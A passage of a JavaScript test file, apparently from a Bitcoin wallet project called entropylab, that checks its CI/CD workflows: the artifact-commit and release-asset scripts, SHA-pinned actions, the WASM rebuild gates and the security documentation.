test("the artifact commit rebases over [skip ci] commits and steps aside for newer sources", { skip: !shellTools && "needs bash and git" }, () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  const artifact = workflowJob(workflow, "artifact");
  const step = workflowSteps(artifact).find((entry) => /name: Commit the generated artifact\n/.test(entry)) ?? "";
  const script = step.split(/\n +run: \|\n/)[1]?.replace(/^ {10}/gm, "").replace(/\$\{\{ secrets\.RELEASE_PUSH_TOKEN \}\}/g, "test-token");
  assert.ok(script, "the artifact commit step runs a script");

  const home = mkdtempSync(join(tmpdir(), "artifact-push-"));
  const env = { ...process.env, HOME: home, GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: join(home, "gitconfig") };
  delete env.GITHUB_OUTPUT;
  const git = (cwd, ...args) => execFileSync("git", args, { cwd, env, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }).trim();
  const commit = (cwd, file, subject) => {
    writeFileSync(join(cwd, file), `${subject}\n`);
    git(cwd, "add", file);
    git(cwd, "-c", "user.name=seed", "-c", "user.email=seed@example.invalid", "commit", "--quiet", "-m", subject);
    git(cwd, "push", "--quiet", "origin", "rock");
    return git(cwd, "rev-parse", "HEAD");
  };
  const run = (name, landed) => {
    const dir = join(home, name), remote = join(dir, "rock.git"), seed = join(dir, "seed"), work = join(dir, "work");
    mkdirSync(dir);
    git(dir, "init", "--quiet", "--bare", remote);
    git(remote, "symbolic-ref", "HEAD", "refs/heads/rock");
    git(dir, "init", "--quiet", seed);
    git(seed, "checkout", "--quiet", "-b", "rock");
    git(seed, "remote", "add", "origin", remote);
    const tested = commit(seed, "source.js", "Merge pull request #1");
    git(dir, "clone", "--quiet", "--depth", "1", "--branch", "rock", pathToFileURL(remote).href, work);
    for (const file of ["entropylab.html", ...wasmModulePaths, "SHA256SUMS.txt", "WASM-SHA256SUMS.txt", "CID.txt"]) {
      mkdirSync(dirname(join(work, file)), { recursive: true });
      writeFileSync(join(work, file), `built from ${tested}\n`);
    }
    const before = landed ? commit(seed, landed.file, landed.subject) : tested;
    const output = join(dir, "github-output");
    writeFileSync(output, "");
    const result = spawnSync(bash, ["-e", "-c", script], { cwd: work, env: { ...env, GITHUB_SHA: tested, GITHUB_OUTPUT: output }, encoding: "utf8" });
    const tip = git(remote, "rev-parse", "rock");
    return {
      tested, before, tip, status: result.status, log: `${result.stdout}${result.stderr}`,
      parent: git(remote, "rev-parse", "rock^"),
      subject: git(remote, "log", "-1", "--format=%s", "rock"),
      html: spawnSync("git", ["show", "rock:entropylab.html"], { cwd: remote, env, encoding: "utf8" }).stdout.trim(),
      superseded: /^superseded=true$/m.test(readFileSync(output, "utf8")),
    };
  };
  try {
    // Nothing landed: the build goes on top of the commit it was built from.
    const quiet = run("quiet");
    assert.equal(quiet.status, 0, quiet.log);
    assert.equal(quiet.parent, quiet.tested, "the artifact sits on the tested commit");
    assert.equal(quiet.subject, "Rebuild site artifact [skip ci]");
    assert.equal(quiet.html, `built from ${quiet.tested}`);
    assert.equal(quiet.superseded, false);

    // A [skip ci] proof upgrade landed: no run will follow it, so the build
    // rebases over it and is published.
    const upgrade = run("upgrade", { file: "entropylab.html.ots", subject: "Upgrade OpenTimestamps proof for entropylab.html [skip ci]" });
    assert.equal(upgrade.status, 0, upgrade.log);
    assert.equal(upgrade.parent, upgrade.before, "the artifact rebases over the [skip ci] commit");
    assert.equal(upgrade.subject, "Rebuild site artifact [skip ci]");
    assert.equal(upgrade.html, `built from ${upgrade.tested}`);
    assert.equal(upgrade.superseded, false);

    // A merge landed: its run publishes the newer sources. This build is not
    // pushed over them, the step still succeeds, and it says it was superseded.
    const merged = run("merged", { file: "source.js", subject: "Merge pull request #2" });
    assert.equal(merged.status, 0, merged.log);
    assert.equal(merged.tip, merged.before, "a superseded build must not land on rock");
    assert.equal(merged.superseded, true, "the step records that its build was superseded");
  } finally {
    rmSync(home, { recursive: true, force: true });
  }
  // The timestamp job stamps this run's candidate onto rock, so it must not
  // run for a superseded build: rock would carry a proof for HTML it does not.
  assert.match(artifact, /^    outputs:\n      superseded: \$\{\{ steps\.commit\.outputs\.superseded \}\}\n/m, "the artifact job exposes whether its build was superseded");
  assert.match(workflowJob(workflow, "timestamp"), /^    if: .*needs\.artifact\.outputs\.superseded != 'true'/m, "the timestamp job skips a superseded build");
});

// A release's assets come from two commits on rock: the HTML, its checksum
// and its CID from the artifact commit, the OpenTimestamps proof from the
// stamp commit after it. v1.0.0rc1 shipped the proof committed before its
// build, which stamps the previous HTML. The release check fails any release
// whose proof, checksum or CID describes other bytes. Its own script runs here
// against scratch releases, with a stub `ots info` that reports the digest
// each scratch proof holds.
test("the release check rejects assets that describe other bytes than the released HTML", { skip: !shellTools && "needs bash and git" }, () => {
  const workflow = read(".github/workflows/release-assets.yml");
  assert.match(workflow, /^on:\n  release:\n    types: \[published\]\n/m, "the check runs when a release is published");
  assert.match(workflow, /^permissions:\n  contents: read\n/m, "the check only reads");
  for (const [, spec] of workflow.matchAll(/^\s*-?\s*uses:\s*(\S+)/gm)) {
    assert.match(spec, /@[0-9a-f]{40}$/, `${spec} must be pinned to a 40-character commit SHA`);
  }
  assert.match(workflow, /--require-hashes --no-deps --only-binary :all: -r "\$GITHUB_WORKSPACE\/\.github\/ots-requirements\.txt"/, "install the hash-locked OTS client");
  assert.match(workflow, /gh release download "\$TAG"/, "the check reads the published assets");
  const step = workflowSteps(workflowJob(workflow, "check")).find((entry) => /name: Check the assets against the released HTML\n/.test(entry)) ?? "";
  const script = step.split(/\n +run: \|\n/)[1]?.replace(/^ {10}/gm, "");
  assert.ok(script, "the check step runs a script");

  // "hello world" and its SHA-256 and CIDv1 from the published vectors. The
  // other digest is the build before v1.0.0rc1, which its first proof
  // stamped; the other CID names the empty input.
  const html = "hello world";
  const digest = "b94d27b9934d3e08a52e52d7da7dabfac484efe37a5380ee9088f7ace2efcde9";
  const cid = "bafkreifzjut3te2nhyekklss27nh3k72ysco7y32koao5eei66wof36n5e";
  const other = "b75d8bc576074e4b0756284bd18cecf83d64408ca005c0334fd26cbb9dbfc1a7";
  const otherCid = "bafkreihdwdcefgh4dqkjv67uzcmw7ojee6xedzdetojuzjevtenxquvyku";
  const stub = "#!/bin/sh\n[ \"$1\" = info ] && [ -f \"$2\" ] || exit 1\nprintf 'File sha256 hash: %s\\nTimestamp:\\n' \"$(cat \"$2\")\"\n";

  const temp = mkdtempSync(join(tmpdir(), "release-assets-"));
  const check = (name, overrides = {}) => {
    const runnerTemp = join(temp, name), release = join(runnerTemp, "release");
    mkdirSync(join(runnerTemp, "ots/bin"), { recursive: true });
    mkdirSync(release);
    writeFileSync(join(runnerTemp, "ots/bin/ots"), stub, { mode: 0o755 });
    const assets = {
      "entropylab.html": html,
      "SHA256SUMS.txt": `${digest}  entropylab.html\n`,
      "CID.txt": `${cid}  entropylab.html\n`,
      "entropylab.html.ots": digest,
      ...overrides,
    };
    for (const [file, body] of Object.entries(assets)) {
      if (body !== null) writeFileSync(join(release, file), body);
    }
    const result = spawnSync(bash, ["-c", script], { cwd: runnerTemp, env: { ...process.env, RUNNER_TEMP: runnerTemp, GITHUB_WORKSPACE: root }, encoding: "utf8" });
    return { status: result.status, log: `${result.stdout}${result.stderr}` };
  };
  try {
    const good = check("good");
    assert.equal(good.status, 0, good.log);

    const staleProof = check("stale-proof", { "entropylab.html.ots": other });
    assert.notEqual(staleProof.status, 0, "a proof of the previous build must fail the release");
    assert.match(staleProof.log, new RegExp(`title=Stale OpenTimestamps proof::.*${other}`));

    const noProof = check("no-proof", { "entropylab.html.ots": null });
    assert.notEqual(noProof.status, 0, "a release without a proof must fail");
    assert.match(noProof.log, /title=Stale OpenTimestamps proof::/);

    const staleSums = check("stale-sums", { "SHA256SUMS.txt": `${other}  entropylab.html\n` });
    assert.notEqual(staleSums.status, 0, "a checksum of other bytes must fail the release");

    const staleCid = check("stale-cid", { "CID.txt": `${otherCid}  entropylab.html\n` });
    assert.notEqual(staleCid.status, 0, "a CID of other bytes must fail the release");
    assert.match(staleCid.log, /title=Stale CID::/);
  } finally {
    rmSync(temp, { recursive: true, force: true });
  }
});

test("repository links follow the Team Ooga Booga ownership", () => {
  for (const path of ["README.md", "CONTRIBUTING.md", "SECURITY.md", "llms.txt", "src/index.html", "src/shell.html", "src/js/app.js"]) {
    assert.doesNotMatch(read(path), /github\.com\/(?:w-s-bitcoin|Team-Ooga-Booga)\/entropylab/, `${path} still links through a former owner`);
  }
  assert.match(read("src/shell.html"), /https:\/\/github\.com\/OogaBoogaX\/entropylab/);
});

test("the GHCR image name is normalized for mixed-case organization logins", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  assert.match(workflow, /id: ghcr-image\n\s+run: echo "name=ghcr\.io\/\$\{GITHUB_REPOSITORY,,\}" >> "\$GITHUB_OUTPUT"/);
  assert.match(workflow, /\$\{\{ steps\.ghcr-image\.outputs\.name \}\}:latest/);
  assert.doesNotMatch(workflow, /ghcr\.io\/\$\{\{ github\.repository \}\}/);
});

// Deliberately parse the workflow's simple job/step layout, not arbitrary YAML.
// Bound sections before matching so another job's needs or upload cannot pass.
function workflowJob(workflow, name) {
  return workflow.match(new RegExp(`^  ${name}:\\n[\\s\\S]*?(?=^  [\\w-]+:|(?![\\s\\S]))`, "m"))?.[0] ?? "";
}
const workflowSteps = (job) => job.match(/^      - [\s\S]*?(?=^      - |(?![\s\S]))/gm) ?? [];
const jobNeeds = (job) => (job.match(/^    needs: \[([^\]\n]*)\]/m)?.[1] ?? "").split(",").map(value => value.trim());

const versionHistorySuite = /test\/(?:validate|dev-build|build-hardening|browser|version)\.test\.mjs\b/;

// Version resolution can sit behind an npm script, and the shard job expands
// test:ci into $files. Follow both so a new job cannot silently return to the
// default shallow checkout.
const resolvesVersion = (command, seen = new Set()) => {
  for (const raw of command.split("\n")) {
    const line = raw.trim();
    if (!line || line.startsWith("#")) continue;
    const shell = line.replace(/^(?:[A-Za-z_]\w*=\S+\s+)+/, "");
    if (/^node scripts\/(?:build|verify-site)\.mjs(?:\s|$)/.test(shell)) return true;
    if (/(?:^|\s)node --test(?:\s|$)/.test(shell) && versionHistorySuite.test(shell)) return true;
    if (/^node --test \$files$/.test(shell)) {
      const shardSuites = pkg.scripts["test:ci"] ?? "";
      if (/\bnode --test\b/.test(shardSuites) && versionHistorySuite.test(shardSuites)) return true;
    }
    for (const match of shell.matchAll(/\bnpm run ([\w:-]+)/g)) {
      const name = match[1];
      if (seen.has(name)) continue;
      const script = pkg.scripts?.[name];
      if (script && resolvesVersion(script, new Set([...seen, name]))) return true;
    }
  }
  return false;
};

const jobResolvesVersion = (job) => workflowSteps(job).some((step) => {
  const single = step.match(/^        run: ([^\n]+)$/m)?.[1];
  if (single && resolvesVersion(single)) return true;
  const block = step.split(/\n +run: \|\n/)[1];
  return Boolean(block && resolvesVersion(block));
});

function versionHistoryProblems(workflowText) {
  const problems = [];
  for (const match of workflowText.matchAll(/^  ([\w-]+):\n[\s\S]*?(?=^  [\w-]+:|(?![\s\S]))/gm)) {
    if (!jobResolvesVersion(match[0])) continue;
    const checkout = workflowSteps(match[0]).find((step) => step.includes("uses: actions/checkout@")) ?? "";
    if (!/^          fetch-depth: 0$/m.test(checkout)) {
      problems.push(`${match[1]} resolves the version but its checkout lacks fetch-depth: 0`);
    }
  }
  return problems;
}

test("every CI job that resolves the version checks out full git history", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  for (const name of [
    "build", "test-ci-shard", "test-browser-engine", "test-invariants", "verify", "reproduce",
  ]) {
    assert.ok(jobResolvesVersion(workflowJob(workflow, name)), `${name} must be covered by the full-history guard`);
  }
  for (const name of ["build-wasm", "test-bitcoind"]) {
    assert.equal(jobResolvesVersion(workflowJob(workflow, name)), false, `${name} does not run a version-resolving command`);
  }
  assert.deepEqual(versionHistoryProblems(workflow), []);
});

test("the full-history checkout guard detects a shallow or newly added version-resolving job", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  const build = workflowJob(workflow, "build");
  const shallow = build.replace("          fetch-depth: 0\n", "");
  assert.notEqual(shallow, build, "fixture: the build checkout must lose full history");
  assert.ok(
    versionHistoryProblems(workflow.replace(build, shallow)).some((problem) => problem.startsWith("build ")),
    "a shallow checkout in a version-resolving job must be detected",
  );
  const future = [
    "  test-version-future:",
    "    runs-on: ubuntu-latest",
    "    steps:",
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7",
    "        with:",
    "          persist-credentials: false",
    "      - name: Run version tests",
    "        run: node --test test/version.test.mjs",
    "",
  ].join("\n");
  const doctored = workflow.replace("  verify:\n", `${future}  verify:\n`);
  assert.notEqual(doctored, workflow, "fixture: a future version-test job must be inserted");
  assert.ok(
    versionHistoryProblems(doctored).some((problem) => problem.startsWith("test-version-future ")),
    "a new shallow job running a listed suite must be detected",
  );
});

const wasmModulePaths = ["src/js/entropylab-wasm-b64.js", "src/js/psbt-wasm-b64.js", "src/js/vanity-wasm-b64.js", "src/js/qr-wasm-b64.js"];
const candidateConsumers = {
  "test-ci-shard": "node --test $files",
  "test-browser-engine": "npm run test:browser",
  "test-browser-check": "npm run test:browser-check",
  "test-invariants": "npm run test:invariants",
  verify: "npm run verify",
  artifact: "git add -f entropylab.html",
  timestamp: "ots stamp entropylab.html",
};

function wasmArtifactFlowProblems(workflow) {
  const problems = [];
  const requireNeeds = (name, dependencies) => {
    for (const dependency of dependencies) {
      if (!jobNeeds(workflowJob(workflow, name)).includes(dependency)) problems.push(`${name} needs ${dependency}`);
    }
  };
  const artifactStep = (steps, action, name) => steps.findIndex(step =>
    step.includes(`uses: actions/${action}@`) && step.includes(`          name: ${name}\n`));
  const upload = (steps, name, paths) => {
    const index = artifactStep(steps, "upload-artifact", name);
    const step = steps[index] ?? "";
    const actual = (step.match(/^          path: \|\n((?:^            [^\n]+\n)+)/m)?.[1] ?? "")
      .trim().split("\n").map(path => path.trim());
    if (index < 0) problems.push(`missing ${name} upload`);
    if (actual.length !== paths.length || paths.some(path => !actual.includes(path))) problems.push(`${name} must upload the explicit file paths`);
    // This fails an empty upload; the explicit path guard catches omissions
    // from the workflow, not individual missing files on a runner's disk.
    if (!/^          if-no-files-found: error$/m.test(step)) problems.push(`${name} must fail an empty upload`);
    return index;
  };
  const buildJob = workflowJob(workflow, "build");
  if (jobNeeds(buildJob).includes("build-wasm")) problems.push("build must not need build-wasm");
  const producer = workflowSteps(workflowJob(workflow, "build-wasm"));
  const uploaded = upload(producer, "entropylab-wasm", wasmModulePaths);
  const tested = producer.findIndex(step => /^        run: node --test /m.test(step));
  if (tested < 0 || uploaded <= tested) problems.push("WASM upload must follow fresh tests");
  const equality = producer.findIndex(step => step.includes("name: Rebuilt WASM must equal the committed modules"));
  const equalityStep = producer[equality] ?? "";
  const equalityPaths = (equalityStep.match(/git diff --exit-code -- ([^;\n]+)/)?.[1] ?? "")
    .trim().split(/\s+/).filter(Boolean);
  if (equality < 0) problems.push("build-wasm must compare the fresh build with the committed modules");
  else {
    if (tested < 0 || equality <= tested) problems.push("WASM equality check must follow fresh tests");
    if (equalityPaths.length !== wasmModulePaths.length || equalityPaths.some((path, index) => path !== wasmModulePaths[index])) {
      problems.push("WASM equality check must use git diff --exit-code on exactly the four committed modules");
    }
    if (!equalityStep.includes("commit the CI-built WASM")) problems.push("WASM equality check must explain how to fix a mismatch");
    const mismatchBlock = equalityStep.match(/^[ \t]*if ! git diff --exit-code -- [^\n]+; then\n([\s\S]*?)^[ \t]*fi[ \t]*$/m)?.[1] ?? "";
    const mismatchLines = mismatchBlock.split("\n").map(line => line.trim());
    const errorAt = mismatchLines.findIndex(line => line.startsWith('echo "::error::'));
    const exitAt = mismatchLines.findIndex(line => line === "exit 1");
    if (errorAt < 0 || exitAt <= errorAt) problems.push("WASM equality check must exit 1 after reporting a mismatch");
  }
  for (const name of ["verify", "attest", "artifact", "preview", "reproduce"]) requireNeeds(name, ["build-wasm"]);
  const verify = workflowJob(workflow, "verify");
  if (!/^    if: \$\{\{ !cancelled\(\) \}\}$/m.test(verify)) problems.push("verify must run unless cancelled");
  const requireBuilds = [
    "      - name: Require the build and the matching WASM rebuild",
    "        run: |",
    '          test "${{ needs.build.result }}" = "success"',
    '          test "${{ needs.build-wasm.result }}" = "success"',
    "",
  ].join("\n");
  if (workflowSteps(verify)[0] !== requireBuilds) problems.push("verify must first require the build and the matching WASM rebuild");
  const build = workflowSteps(buildJob);
  const downloaded = artifactStep(build, "download-artifact", "entropylab-wasm");
  const compiled = build.findIndex(step => /^        run: npm run build$/m.test(step));
  const checkout = build.findIndex(step => step.includes("uses: actions/checkout@"));
  if (downloaded >= 0) problems.push("build must not download entropylab-wasm");
  if (checkout < 0 || compiled <= checkout) problems.push("build must checkout, then compile");
  const candidate = upload(build, "entropylab-candidate", ["entropylab.html", "service-worker.js", ...wasmModulePaths]);
  if (compiled < 0 || candidate <= compiled) problems.push("candidate upload must follow compilation");
  for (const [name, command] of Object.entries(candidateConsumers)) {
    requireNeeds(name, ["build"]);
    const job = workflowJob(workflow, name);
    const steps = workflowSteps(job);
    const download = artifactStep(steps, "download-artifact", "entropylab-candidate");
    const checkout = steps.findIndex(step => step.includes("uses: actions/checkout@"));
    const consume = steps.findIndex(step => step.includes(command));
    const destination = steps[download]?.match(/^          path: (.+)$/m)?.[1];
    if (download < 0 || (destination !== undefined && destination !== ".")) problems.push(`${name} must download candidate into the workspace root`);
    if (checkout < 0 || download <= checkout || consume <= download) problems.push(`${name} must checkout, download candidate, then consume it`);
    if (/npm run build:wasm/.test(job)) problems.push(`${name} must not recompile WASM`);
  }
  return problems;
}

test("committed WASM travels through the single candidate and the rebuild gates release", () => {
  assert.deepEqual(wasmArtifactFlowProblems(read(".github/workflows/ci-cd.yml")), []);
});

test("the WASM artifact flow guard detects broken handoffs", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  assert.deepEqual(wasmArtifactFlowProblems(workflow), [], "mutation baseline satisfies the contract");
  const reject = (name, mutate, expected) => {
    const original = workflowJob(workflow, name);
    const changed = mutate(original);
    assert.notEqual(changed, original, `${name}: mutation must change its fixture`);
    const problems = wasmArtifactFlowProblems(workflow.replace(original, changed));
    assert.ok(problems.some(problem => problem.includes(expected)), `${name}: expected ${expected}; got ${problems.join("; ")}`);
  };
  const moveStepBefore = (job, moving, before) => {
    const steps = workflowSteps(job);
    const source = steps.find(step => step.includes(moving));
    const target = steps.find(step => step.includes(before));
    assert.ok(source && target && source !== target, "reordering fixture has distinct steps");
    return job.replace(source, "").replace(target, source + target);
  };
  reject("build", job => job.replace("    outputs:\n", "    needs: [build-wasm]\n    outputs:\n"), "build must not need build-wasm");
  reject("build", job => job.replace("      - name: Build static site\n", "      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: entropylab-wasm\n          path: src/js\n      - name: Build static site\n"), "build must not download entropylab-wasm");
  for (const [name, artifact] of [["build-wasm", "entropylab-wasm"], ["build", "entropylab-candidate"]]) {
    for (const path of name === "build" ? ["entropylab.html", "service-worker.js", ...wasmModulePaths] : wasmModulePaths) {
      reject(name, job => job.replace(`            ${path}\n`, ""), `${artifact} must upload the explicit file paths`);
    }
    reject(name, job => job.replace("if-no-files-found: error", "if-no-files-found: warn"), `${artifact} must fail an empty upload`);
    reject(name, job => {
      const step = workflowSteps(job).find(step => step.includes(`          name: ${artifact}\n`));
      return job.replace(step, "");
    }, `missing ${artifact} upload`);
  }
  reject("build-wasm", job => moveStepBefore(job, "          name: entropylab-wasm\n", "run: node --test"), "WASM upload must follow fresh tests");
  reject("build-wasm", job => {
    const step = workflowSteps(job).find(step => step.includes("name: Rebuilt WASM must equal the committed modules"));
    return job.replace(step, "");
  }, "build-wasm must compare the fresh build with the committed modules");
  reject("build-wasm", job => job.replace(" src/js/psbt-wasm-b64.js src/js/vanity-wasm-b64.js", " src/js/vanity-wasm-b64.js"), "WASM equality check must use git diff --exit-code");
  reject("build-wasm", job => job.replace("git diff --exit-code --", "git diff --quiet --"), "WASM equality check must use git diff --exit-code");
  reject("build-wasm", job => moveStepBefore(job, "name: Rebuilt WASM must equal the committed modules", "run: node --test"), "WASM equality check must follow fresh tests");
  reject("build-wasm", job => job.replace("commit the CI-built WASM", "commit fresh WASM"), "WASM equality check must explain how to fix a mismatch");
  reject("build-wasm", job => job.replace("            exit 1\n", ""), "WASM equality check must exit 1 after reporting a mismatch");
  for (const name of ["verify", "attest", "artifact", "preview", "reproduce"]) {
    reject(name, job => job.replace(/build-wasm, |, build-wasm|build-wasm/, ""), `${name} needs build-wasm`);
  }
  reject("verify", job => job.replace("    if: ${{ !cancelled() }}\n", ""), "verify must run unless cancelled");
  for (const line of [
    '          test "${{ needs.build.result }}" = "success"\n',
    '          test "${{ needs.build-wasm.result }}" = "success"\n',
  ]) {
    reject("verify", job => job.replace(line, ""), "verify must first require the build and the matching WASM rebuild");
  }
  reject("verify", job => {
    const step = workflowSteps(job).find(step => step.includes("name: Require the build and the matching WASM rebuild"));
    return job.replace(step, "");
  }, "verify must first require the build and the matching WASM rebuild");
  reject("build", job => moveStepBefore(job, "run: npm run build\n", "uses: actions/checkout@"), "build must checkout, then compile");
  reject("build", job => moveStepBefore(job, "          name: entropylab-candidate\n", "run: npm run build\n"), "candidate upload must follow compilation");
  for (const [name, command] of Object.entries(candidateConsumers)) {
    // Later jobs still have needs: [build]; they must never mask this loss.
    reject(name, job => job.replace(/^(    needs: \[)build(?:, )?/m, "$1"), `${name} needs build`);
    reject(name, job => job.replace("name: entropylab-candidate\n", "name: wrong-candidate\n"), `${name} must download candidate`);
    reject(name, job => job.replace("name: entropylab-candidate\n", "name: entropylab-candidate\n          path: src/js\n"), `${name} must download candidate`);
    reject(name, job => moveStepBefore(job, "          name: entropylab-candidate\n", "uses: actions/checkout@"), `${name} must checkout`);
    reject(name, job => moveStepBefore(job, command, "          name: entropylab-candidate\n"), `${name} must checkout`);
  }
  // The plan-only --check also names ci-shard.mjs; deleting the actual test
  // command must not leave the candidate looking consumed.
  reject("test-ci-shard", job => job.replace(/^          node --test .*$/m, ""), "test-ci-shard must checkout, download candidate, then consume it");
  reject("artifact", job => job + "      - run: npm run build:wasm\n", "artifact must not recompile WASM");
  assert.equal(workflowJob("  first:\n    needs: []\n  last:\n    needs: [build]", "first"), "  first:\n    needs: []\n");
  assert.deepEqual(jobNeeds(workflowJob("  last:\n    needs: [build]", "last")), ["build"], "last job works without a trailing newline");
});

test("every gate and publication path consumes the single tested candidate (issue #93)", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  // One build records the candidate's SHA-256 and shares the exact object.
  assert.match(workflowJob(workflow, "build"), /^    outputs:\n\s*sha256: \$\{\{ steps\.digest\.outputs\.sha256 \}\}/m);
  assert.match(workflow, /actions\/upload-artifact@[0-9a-f]{40}/);
  // Each job that reads the compiled artifact downloads that object and
  // verifies its digest instead of rebuilding it.
  for (const job of ["test-ci-shard", "test-browser-engine", "test-browser-check", "test-invariants", "verify", "artifact", "timestamp"]) {
    const section = workflowJob(workflow, job);
    assert.ok(section, `${job} job is missing`);
    assert.match(section, /actions\/download-artifact@[0-9a-f]{40}/, `${job} must download the tested candidate`);
    assert.match(section, /sha256sum -c -/, `${job} must verify the candidate digest`);
    assert.doesNotMatch(section, /^\s+run: npm run build\s*$/m, `${job} must not rebuild the wallet HTML`);
  }
  // The repository artifact cannot be committed when unit or browser tests
  // fail, or when a second in-image WASM build disagrees with the candidate.
  for (const dependency of ["build", "verify", "test-ci", "test-browser", "build-wasm", "fuzz-lifehash", "fuzz-lifehash-cpp", "fuzz-msig", "reproduce"]) {
    assert.ok(jobNeeds(workflowJob(workflow, "artifact")).includes(dependency), `artifact needs ${dependency}`);
  }
});

test("third-party actions are immutable and deployment is test-gated", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  assert.doesNotMatch(workflow, /^\s*uses:\s*[^\s]+@(?![0-9a-f]{40}(?:\s|$))/m);
  for (const job of ["test-ci-shard", "test-browser-engine"]) {
    for (const dependency of ["build", "setup"]) assert.ok(jobNeeds(workflowJob(workflow, job)).includes(dependency), `${job} needs ${dependency}`);
  }
  assert.ok(jobNeeds(workflowJob(workflow, "test-ci")).includes("test-ci-shard"), "test-ci needs test-ci-shard");
  assert.ok(jobNeeds(workflowJob(workflow, "test-browser")).includes("test-browser-engine"), "test-browser needs test-browser-engine");
  // The WASM gate must rebuild the bindings from the Rust sources inside the
  // pinned dev image, test the fresh build, and block both the artifact commit
  // and the Pages deploy.
  const rebuild = workflowSteps(workflowJob(workflow, "build-wasm")).find((step) => BUILD_WASM_COMMAND.test(step)) ?? "";
  assert.match(rebuild, IN_IMAGE_BUILD, "build-wasm rebuilds the bindings inside the pinned dev image");
  assert.deepEqual(wasmGateProblems(workflow), []);
  for (const dependency of ["build", "verify", "test-ci", "test-browser", "build-wasm", "fuzz-lifehash", "fuzz-lifehash-cpp", "fuzz-msig", "reproduce"]) {
    // #1406: rock no longer deploys production; what rock publishes is the
    // preview site, and it still waits for every gate.
    assert.ok(jobNeeds(workflowJob(workflow, "preview")).includes(dependency), `preview needs ${dependency}`);
  }
});

// The rebuild only counts as `npm run build:wasm` alone on its own line — a
// step's `run:` or a line of its script — never a comment or an argument that
// merely mentions it. It must also run in the pinned dev image, whose clang
// produces the release bytes, not on the runner.
const BUILD_WASM_COMMAND = /^ +(?:run: )?npm run build:wasm$/m;
const IN_IMAGE_BUILD = /docker run --rm --platform linux\/amd64 [\s\S]*?entropylab-dev:local[\s\S]*?^ +npm run build:wasm$/m;

// The build-wasm gate only guards the crate if (a) the job rebuilds the
// bindings, in the pinned image, before testing them, (b) the test step lives
// in the build-wasm job itself, and (c) every suite that exercises the WASM
// boundary runs against that fresh build. Returns the list of ways the gate is
// broken, so the same check can be exercised against doctored workflows below.
function wasmGateProblems(workflow) {
  const problems = [];
  const job = workflowJob(workflow, "build-wasm");
  if (!job) return ["the build-wasm job is missing"];
  const buildStep = workflowSteps(job).find((step) => BUILD_WASM_COMMAND.test(step));
  const buildAt = buildStep ? job.indexOf(buildStep) : -1;
  const testAt = job.search(/^\s*run: node --test /m);
  if (buildAt === -1) problems.push("the build-wasm job never rebuilds the bindings from the Rust sources");
  else if (!IN_IMAGE_BUILD.test(buildStep)) problems.push("the build-wasm rebuild does not run inside the pinned dev image");
  if (testAt === -1) {
    problems.push("the build-wasm job runs no test suites against the fresh build");
    return problems;
  }
  if (buildAt !== -1 && buildAt > testAt) {
    problems.push("build-wasm tests run before the rebuild, so they exercise the committed artifact instead");
  }
  const step = job.match(/^\s*run: node --test ([^\n]+)$/m)[1];
  for (const suite of readdirSync(join(root, "test")).filter((name) => name.endsWith("-wasm.test.mjs"))) {
    if (!step.includes(`test/${suite}`)) problems.push(`build-wasm must run test/${suite} against the fresh build`);
  }
  return problems;
}

test("the WASM gate check detects its own failure modes", () => {
  // A gate assertion that cannot fail is not a gate. Doctor the real workflow
  // each way the check exists to catch and require detection every time.
  const workflow = read(".github/workflows/ci-cd.yml");
  const suite = readdirSync(join(root, "test")).find((name) => name.endsWith("-wasm.test.mjs"));
  const dropped = workflow.replace(` test/${suite}`, "");
  assert.notEqual(dropped, workflow, "fixture: the suite name must appear in the workflow");
  assert.ok(
    wasmGateProblems(dropped).some((problem) => problem.includes(suite)),
    "dropping a WASM suite from the gate must be detected",
  );
  const reordered = workflow.replace(
    /( {6}- name: Rebuild the WASM artifacts inside the pinned image\n[\s\S]*?cargo test --locked --lib'\n)( {6}- name: Test the freshly built bindings\n {8}run: node --test [^\n]+\n)/,
    "$2$1",
  );
  assert.notEqual(reordered, workflow, "fixture: the build and test steps must be reorderable");
  assert.ok(
    wasmGateProblems(reordered).some((problem) => problem.includes("before the rebuild")),
    "testing before rebuilding must be detected",
  );
  const noTest = workflow.replace(/^\s*- name: Test the freshly built bindings\n\s*run: node --test [^\n]+\n/m, "");
  assert.notEqual(noTest, workflow, "fixture: the fresh-build test step must exist");
  assert.ok(
    wasmGateProblems(noTest).some((problem) => problem.includes("no test suites")),
    "deleting the fresh-build test step must be detected",
  );
  // A rebuild that survives only as a comment is no rebuild: the node suites
  // would then test, and the job would upload, the committed modules.
  const gateJob = workflowJob(workflow, "build-wasm");
  const commented = workflow.replace(gateJob, gateJob.replace(/^( +)npm run build:wasm$/m, "$1true # npm run build:wasm"));
  assert.notEqual(commented, workflow, "fixture: the in-image rebuild command must exist");
  assert.ok(
    wasmGateProblems(commented).some((problem) => problem.includes("never rebuilds")),
    "a commented-out rebuild must be detected",
  );
  // A rebuild on the runner compiles with the runner's clang, not the image's.
  const onRunner = workflow.replace(
    /( {6}- name: Rebuild the WASM artifacts inside the pinned image\n)[\s\S]*?cargo test --locked --lib'\n/,
    "$1        run: npm run build:wasm\n",
  );
  assert.notEqual(onRunner, workflow, "fixture: the in-image rebuild step must be replaceable");
  assert.ok(
    wasmGateProblems(onRunner).some((problem) => problem.includes("pinned dev image")),
    "a rebuild outside the pinned image must be detected",
  );
  // test:ci also exercises the fresh modules delivered with the candidate.
  const ciScript = pkg.scripts["test:ci"];
  for (const suiteName of readdirSync(join(root, "test")).filter((name) => name.endsWith("-wasm.test.mjs"))) {
    assert.ok(ciScript.includes(`test/${suiteName}`), `test:ci must also run test/${suiteName} against the candidate modules`);
  }
});

test("the intentional low-entropy recovery behavior is documented", () => {
  const security = read("SECURITY.md");
  assert.match(security, /low-entropy dice and card transcripts are accepted intentionally/i);
  assert.match(security, /does not claim that hashing a short input\s+makes it secure/i);
});

test("the limits of memory erasure are documented", () => {
  const security = read("SECURITY.md");
  const section = security.split(/^## What the page can and cannot erase$/m)[1]?.split(/^## /m)[0];
